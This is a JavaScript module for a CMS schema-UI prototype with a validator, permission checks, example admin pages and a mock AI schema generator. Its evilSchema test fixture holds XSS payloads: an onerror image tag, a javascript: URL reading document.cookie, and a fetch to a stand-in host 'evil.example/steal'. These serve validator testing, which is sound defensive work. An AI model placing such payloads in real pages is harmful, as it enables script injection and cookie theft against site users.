/* CMS Schema UI 核心：注册表 / 校验器 / 编译器 / 权限复检 / 示例 Schema / 模拟 AI 生成
   纯逻辑，无 DOM 依赖，可在浏览器与 Node 中运行。规格见 cms-schema-ui-dsl-v1.md */
"use strict";

/* ---------- 组件注册表 v1 ---------- */
const COMPONENTS = {
  "stack":    {props:["gap","children"], required:["children"], container:true},
  "grid":     {props:["cols","children"], required:["children"], container:true},
  "card":     {props:["title","children"], required:["children"], container:true},
  "tabs":     {props:["tabs"], required:["tabs"]},
  "text":     {props:["value","variant"], required:["value"]},
  "stat-row": {props:["items"], required:["items"]},
  "alert":    {props:["level","value"], required:["value"]},
  "progress": {props:["label","value","max"], required:["value"]},
  "table":    {props:["source","columns","rowActions","pagination"], required:["source","columns"]},
  "list":     {props:["source","titleField","metaField","badgeField"], required:["source"]},
  "chart":    {props:["kind","source","labelField","valueField","title"], required:["source"]},
  "form":     {props:["fields","submitLabel","action"], required:["fields","action"]},
  "button":   {props:["label","variant","action","confirm"], required:["label","action"]},
  "divider":  {props:[], required:[]},
  "image":    {props:["src","alt"], required:["src","alt"]},
  "timeline": {props:["source","titleField","timeField"], required:["source"]}
};
const COMMON_PROPS = ["type","visibleWhen"];
const FORBIDDEN_KEYS = ["__html","innerHTML","onClick","onerror","style","className","href","script","eval"];
const BUDGET = {maxNodes:2000, maxDepth:12, maxText:2000, maxQueries:20, maxBytes:256*1024};
const BINDING_RE = /^\$(data|state|row|context|form)(\.[A-Za-z0-9_]+)*$/;
const isBinding = v => typeof v === "string" && v.startsWith("$");

/* ---------- 校验器 ---------- */
function scanForbidden(node, path, issues){
  if(Array.isArray(node)){ node.forEach((n,i)=>scanForbidden(n,path+"["+i+"]",issues)); return; }
  if(node && typeof node === "object"){
    for(const k of Object.keys(node)){
      if(FORBIDDEN_KEYS.includes(k)) issues.push({code:"forbidden_key",path:path+"."+k,msg:"禁止字段 "+k});
      scanForbidden(node[k], path+"."+k, issues);
    }
  }
}
function validateAction(action, path, ctx, issues, confirm){
  if(!action || typeof action !== "object"){ issues.push({code:"bad_action",path,msg:"action 必须是对象"}); return; }
  if(action.tool){
    const tool = ctx.tools[action.tool];
    if(!tool){ issues.push({code:"unknown_tool",path,msg:"未知工具 "+action.tool}); return; }
    if((tool.risk==="publish"||tool.risk==="destructive") && !confirm)
      issues.push({code:"confirm_required",path,msg:"工具 "+action.tool+" 风险 "+tool.risk+"，必须带确认"});
    for(const [k,v] of Object.entries(action.params||{}))
      if(isBinding(v) && !BINDING_RE.test(v)) issues.push({code:"bad_binding",path:path+".params."+k,msg:"非法绑定 "+v});
  } else if(action.navigate){
    if(!/^\/[A-Za-z0-9/_-]*$/.test(action.navigate)) issues.push({code:"bad_url",path,msg:"非法站内路径 "+action.navigate});
  } else issues.push({code:"bad_action",path,msg:"action 必须含 tool 或 navigate"});
}
function validateNode(node, path, depth, ctx, issues, counter){
  counter.nodes++;
  if(counter.nodes > BUDGET.maxNodes){
    if(!counter.budgetHit){ counter.budgetHit = true;
      issues.push({code:"budget_nodes",path,msg:"节点数超过预算 "+BUDGET.maxNodes}); }
    return;
  }
  if(depth > BUDGET.maxDepth){ issues.push({code:"budget_depth",path,msg:"嵌套深度超过 "+BUDGET.maxDepth}); return; }
  if(!node || typeof node !== "object" || Array.isArray(node)){ issues.push({code:"bad_node",path,msg:"节点必须是对象"}); return; }
  const spec = COMPONENTS[node.type];
  if(!spec){ issues.push({code:"unknown_component",path,msg:"未知组件 "+String(node.type)}); return; }
  const allowed = new Set([...COMMON_PROPS, ...spec.props]);
  for(const k of Object.keys(node))
    if(!allowed.has(k)) issues.push({code:"unknown_prop",path:path+"."+k,msg:"组件 "+node.type+" 不允许属性 "+k});
  for(const r of spec.required)
    if(node[r] === undefined) issues.push({code:"missing_prop",path,msg:"组件 "+node.type+" 缺少必填属性 "+r});
  if(typeof node.value === "string" && node.value.length > BUDGET.maxText)
    issues.push({code:"budget_text",path,msg:"文本超过 "+BUDGET.maxText+" 字"});
  if(node.type === "image" && typeof node.src === "string" && !/^(https:\/\/|\/)/.test(node.src))
    issues.push({code:"bad_url",path:path+".src",msg:"图片地址协议不允许: "+node.src.slice(0,40)});
  if(node.visibleWhen !== undefined &&
     !(typeof node.visibleWhen === "string" && BINDING_RE.test(node.visibleWhen.split(" ")[0])))
    issues.push({code:"bad_binding",path:path+".visibleWhen",msg:"visibleWhen 必须是受限绑定表达式"});
  if(node.type === "button") validateAction(node.action, path+".action", ctx, issues, node.confirm);
  if(node.type === "form") validateAction(node.action, path+".action", ctx, issues, true);
  if(node.type === "table" && Array.isArray(node.rowActions))
    node.rowActions.forEach((a,i)=>validateAction(a.action, path+".rowActions["+i+"].action", ctx, issues, a.confirm));
  if(spec.container && Array.isArray(node.children))
    node.children.forEach((c,i)=>validateNode(c, path+".children["+i+"]", depth+1, ctx, issues, counter));
  if(node.type === "tabs" && Array.isArray(node.tabs))
    node.tabs.forEach((t,i)=>{ if(t && t.children)
      validateNode({type:"stack",children:t.children}, path+".tabs["+i+"]", depth+1, ctx, issues, counter); });
}
function validateSchema(schema, ctx){
  const issues = [];
  if(!schema || typeof schema !== "object")
    return {ok:false, issues:[{code:"bad_schema",path:"$",msg:"Schema 必须是对象"}]};
  const bytes = JSON.stringify(schema).length;
  if(bytes > BUDGET.maxBytes) issues.push({code:"budget_bytes",path:"$",msg:"Schema 体积超过 256KB"});
  if(schema.schemaVersion !== 1) issues.push({code:"bad_version",path:"$.schemaVersion",msg:"schemaVersion 必须为 1"});
  if(!/^[a-z0-9][a-z0-9-]*$/.test(schema.id||"")) issues.push({code:"bad_id",path:"$.id",msg:"id 必须是 slug"});
  if(!schema.title || String(schema.title).length > 80) issues.push({code:"bad_title",path:"$.title",msg:"title 必填且 ≤80 字"});
  scanForbidden(schema, "$", issues);
  const data = schema.data || {};
  if(Object.keys(data).length > BUDGET.maxQueries)
    issues.push({code:"budget_queries",path:"$.data",msg:"查询数超过 "+BUDGET.maxQueries});
  for(const [name,q] of Object.entries(data)){
    if(!q || !ctx.tools[q.query]) issues.push({code:"unknown_tool",path:"$.data."+name,msg:"未知查询工具 "+(q&&q.query)});
    else if(ctx.tools[q.query].risk !== "read") issues.push({code:"query_not_read",path:"$.data."+name,msg:"数据查询只能用 read 工具"});
  }
  const counter = {nodes:0};
  if(schema.layout) validateNode(schema.layout, "$.layout", 1, ctx, issues, counter);
  else issues.push({code:"missing_layout",path:"$.layout",msg:"缺少 layout"});
  return {ok:issues.length===0, issues, nodes:counter.nodes, bytes};
}

/* ---------- 编译器（校验 + 渲染计划 + 内容哈希缓存） ---------- */
const _compileCache = new Map();
function hashStr(s){ let h=0x811c9dc5; for(let i=0;i<s.length;i++){ h^=s.charCodeAt(i); h=Math.imul(h,0x01000193)>>>0; } return h.toString(16); }
function compileSchema(schema, ctx){
  const key = hashStr(JSON.stringify(schema));
  if(_compileCache.has(key)) return Object.assign({}, _compileCache.get(key), {cacheHit:true});
  const t0 = Date.now();
  const v = validateSchema(schema, ctx);
  const plan = {key, ok:v.ok, issues:v.issues, nodes:v.nodes, bytes:v.bytes,
    deps:Object.keys(schema.data||{}), schema, compileMs:Date.now()-t0, cacheHit:false};
  if(v.ok) _compileCache.set(key, plan);
  return plan;
}

/* ---------- 权限复检：有效权限 = 插件批准能力 ∩ 用户权限 ---------- */
function authorize(toolName, ctx){
  const tool = ctx.tools[toolName];
  if(!tool) return {ok:false, reason:"未知工具"};
  if(!ctx.pluginCaps.includes(tool.cap)) return {ok:false, reason:"插件未获能力 "+tool.cap};
  if(!ctx.userCaps.includes(tool.cap)) return {ok:false, reason:"当前用户无能力 "+tool.cap};
  return {ok:true, tool};
}
function resolveBinding(expr, scope){
  if(!isBinding(expr)) return expr;
  const parts = expr.slice(1).split(".");
  let cur = scope[parts[0]];
  for(const p of parts.slice(1)){ if(cur == null) return undefined; cur = cur[p]; }
  return cur;
}

/* ---------- Tool Registry（原型模拟） ---------- */
const TOOLS = {
  "content.list":            {risk:"read",  cap:"content:read"},
  "plugin.seo.summary":      {risk:"read",  cap:"content:read"},
  "plugin.seo.audit":        {risk:"write", cap:"content:write"},
  "plugin.seo.audit_batch":  {risk:"write", cap:"content:write"},
  "inquiry.stats":           {risk:"read",  cap:"inquiry:read"},
  "inquiry.list":            {risk:"read",  cap:"inquiry:read"},
  "inquiry.assign":          {risk:"write", cap:"inquiry:write"},
  "product.list":            {risk:"read",  cap:"content:read"},
  "product.summary":         {risk:"read",  cap:"content:read"},
  "settings.save":           {risk:"write", cap:"settings:write"},
  "content.publish":         {risk:"publish", cap:"content:publish"}
};
const ROLE_CAPS = {
  admin:  ["content:read","content:write","content:publish","inquiry:read","inquiry:write","settings:write"],
  editor: ["content:read","content:write","inquiry:read","inquiry:write"],
  viewer: ["content:read","inquiry:read"]
};
/* 插件被批准的能力（安装时管理员批准；注意：不含 content:publish） */
const PLUGIN_CAPS = ["content:read","content:write","inquiry:read","inquiry:write","settings:write"];

/* ---------- 示例 Schema：SEO 审计插件页 ---------- */
const SEO_SCHEMA = {
  schemaVersion:1, id:"seo-audit", title:"SEO 审计", slot:"admin.page",
  data:{
    summary:{query:"plugin.seo.summary", params:{}},
    articles:{query:"content.list", params:{type:"article"}}
  },
  layout:{type:"stack", gap:"md", children:[
    {type:"stat-row", items:[
      {label:"已审计文章", value:"$data.summary.total"},
      {label:"平均 SEO 分", value:"$data.summary.avgScore", format:"number:1"},
      {label:"未评分", value:"$data.summary.unscored"}
    ]},
    {type:"card", title:"文章列表", children:[
      {type:"table", source:"$data.articles.items",
       columns:[
         {field:"title", label:"标题"},
         {field:"status", label:"状态", component:"badge"},
         {field:"seoScore", label:"SEO 分", component:"score-badge"}
       ],
       rowActions:[
         {label:"重新审计",
          action:{tool:"plugin.seo.audit", params:{id:"$row.id"}, refresh:["articles","summary"], toast:"审计完成"}}
       ]}
    ]},
    {type:"button", label:"批量审计未评分文章", variant:"primary",
     confirm:{title:"确认批量审计？", body:"将对所有未评分文章运行 SEO 审计。"},
     action:{tool:"plugin.seo.audit_batch", params:{}, refresh:["articles","summary"], toast:"批量审计完成"}}
  ]}
};

/* ---------- 示例 Schema：外贸询盘插件页 ---------- */
const INQUIRY_SCHEMA = {
  schemaVersion:1, id:"inquiry-board", title:"询盘看板", slot:"admin.page",
  data:{
    stats:{query:"inquiry.stats", params:{}},
    recent:{query:"inquiry.list", params:{}}
  },
  layout:{type:"stack", gap:"md", children:[
    {type:"stat-row", items:[
      {label:"本月询盘", value:"$data.stats.total"},
      {label:"待跟进", value:"$data.stats.pending"},
      {label:"已报价", value:"$data.stats.quoted"}
    ]},
    {type:"grid", cols:2, children:[
      {type:"card", title:"近 7 天询盘量", children:[
        {type:"chart", kind:"bar", source:"$data.stats.daily", labelField:"day", valueField:"count"}
      ]},
      {type:"card", title:"最新询盘", children:[
        {type:"list", source:"$data.recent.items", titleField:"company", metaField:"country", badgeField:"status"}
      ]}
    ]},
    {type:"alert", level:"warning", value:"有询盘超过 24 小时未跟进，建议优先处理。", visibleWhen:"$data.stats.pending > 0"}
  ]}
};

/* ---------- 示例 Schema：插件设置页（表单） ---------- */
const SETTINGS_SCHEMA = {
  schemaVersion:1, id:"seo-settings", title:"SEO 插件设置", slot:"settings.tab",
  data:{},
  layout:{type:"card", title:"审计设置", children:[
    {type:"form", submitLabel:"保存设置",
     action:{tool:"settings.save", params:{}, toast:"设置已保存"},
     fields:[
       {name:"autoAudit", label:"发布时自动审计", kind:"checkbox", value:true},
       {name:"minScore", label:"最低 SEO 分（低于则警告）", kind:"number", value:60},
       {name:"language", label:"报告语言", kind:"select", value:"zh",
        options:[{value:"zh",label:"中文"},{value:"en",label:"English"}]},
       {name:"notes", label:"备注", kind:"textarea", value:""}
     ]}
  ]}
};

/* ---------- 模拟 AI 生成（真实系统为模型结构化输出） ---------- */
function generateSchema(prompt){
  const p = String(prompt||"");
  if(/询盘|inquiry/i.test(p)) return JSON.parse(JSON.stringify(
    Object.assign({}, INQUIRY_SCHEMA, {id:"ai-inquiry-board", title:"AI 生成 · 询盘看板"})));
  if(/seo|审计/i.test(p)) return JSON.parse(JSON.stringify(
    Object.assign({}, SEO_SCHEMA, {id:"ai-seo-audit", title:"AI 生成 · SEO 审计"})));
  /* 产品/库存：现场组装一份新 Schema，证明生成的是结构而非套模板 */
  return {
    schemaVersion:1, id:"ai-product-board", title:"AI 生成 · 产品库存看板", slot:"admin.page",
    data:{
      summary:{query:"product.summary", params:{}},
      products:{query:"product.list", params:{}}
    },
    layout:{type:"stack", gap:"md", children:[
      {type:"stat-row", items:[
        {label:"产品总数", value:"$data.summary.total"},
        {label:"库存预警", value:"$data.summary.lowStock"},
        {label:"已上架", value:"$data.summary.published"}
      ]},
      {type:"card", title:"产品列表", children:[
        {type:"table", source:"$data.products.items",
         columns:[
           {field:"name", label:"产品"},
           {field:"sku", label:"SKU"},
           {field:"stock", label:"库存", component:"number"},
           {field:"status", label:"状态", component:"badge"}
         ],
         rowActions:[]}
      ]},
      {type:"progress", label:"上架完成度", value:"$data.summary.published", max:"$data.summary.total"}
    ]}
  };
}

/* ---------- 恶意 Schema（安全测试）与自动修复 ---------- */
function evilSchema(){
  const children = [
    {type:"text", value:"限时优惠，点击领取", __html:"<img src=x onerror=alert(1)>"},
    {type:"image", src:"javascript:alert(document.cookie)", alt:"x"},
    {type:"script-runner", code:"fetch('https://evil.example/steal')"},
    {type:"button", label:"一键发布全部", variant:"primary",
     action:{tool:"content.publish", params:{all:true}}}   /* publish 风险且无确认 */
  ];
  for(let i=0;i<2100;i++) children.push({type:"text", value:"填充节点 "+i});  /* 超节点预算 */
  return {schemaVersion:1, id:"evil-page", title:"恶意页面", slot:"admin.page",
    data:{}, layout:{type:"stack", gap:"md", children}};
}
/* 模拟模型自修复：按 issues 逐项修正（真实系统由模型重写，校验器不变） */
function repairSchema(schema, issues){
  const s = JSON.parse(JSON.stringify(schema));
  const codes = new Set(issues.map(i=>i.code));
  function clean(node){
    if(Array.isArray(node)) return node.map(clean).filter(Boolean);
    if(node && typeof node === "object"){
      if(node.type && !COMPONENTS[node.type]) return null;              /* 删未知组件 */
      const out = {};
      for(const [k,v] of Object.entries(node)){
        if(FORBIDDEN_KEYS.includes(k)) continue;                        /* 删禁止字段 */
        out[k] = clean(v);
      }
      if(out.type === "image" && !/^(https:\/\/|\/)/.test(out.src||"")) return null;
      if(out.type === "button" && out.action && out.action.tool){
        const t = TOOLS[out.action.tool];
        if(t && (t.risk==="publish"||t.risk==="destructive") && !out.confirm)
          out.confirm = {title:"确认执行？", body:"该操作风险等级为 "+t.risk+"。"};
      }
      return out;
    }
    return node;
  }
  s.layout = clean(s.layout);
  if(codes.has("budget_nodes") && s.layout && Array.isArray(s.layout.children))
    s.layout.children = s.layout.children.slice(0, 50);                 /* 截断到预算内 */
  s.title = "修复后的页面";
  return s;
}

if(typeof module !== "undefined" && module.exports){
  module.exports = {COMPONENTS, BUDGET, TOOLS, ROLE_CAPS, PLUGIN_CAPS,
    validateSchema, compileSchema, authorize, resolveBinding,
    SEO_SCHEMA, INQUIRY_SCHEMA, SETTINGS_SCHEMA, generateSchema, evilSchema, repairSchema};
}
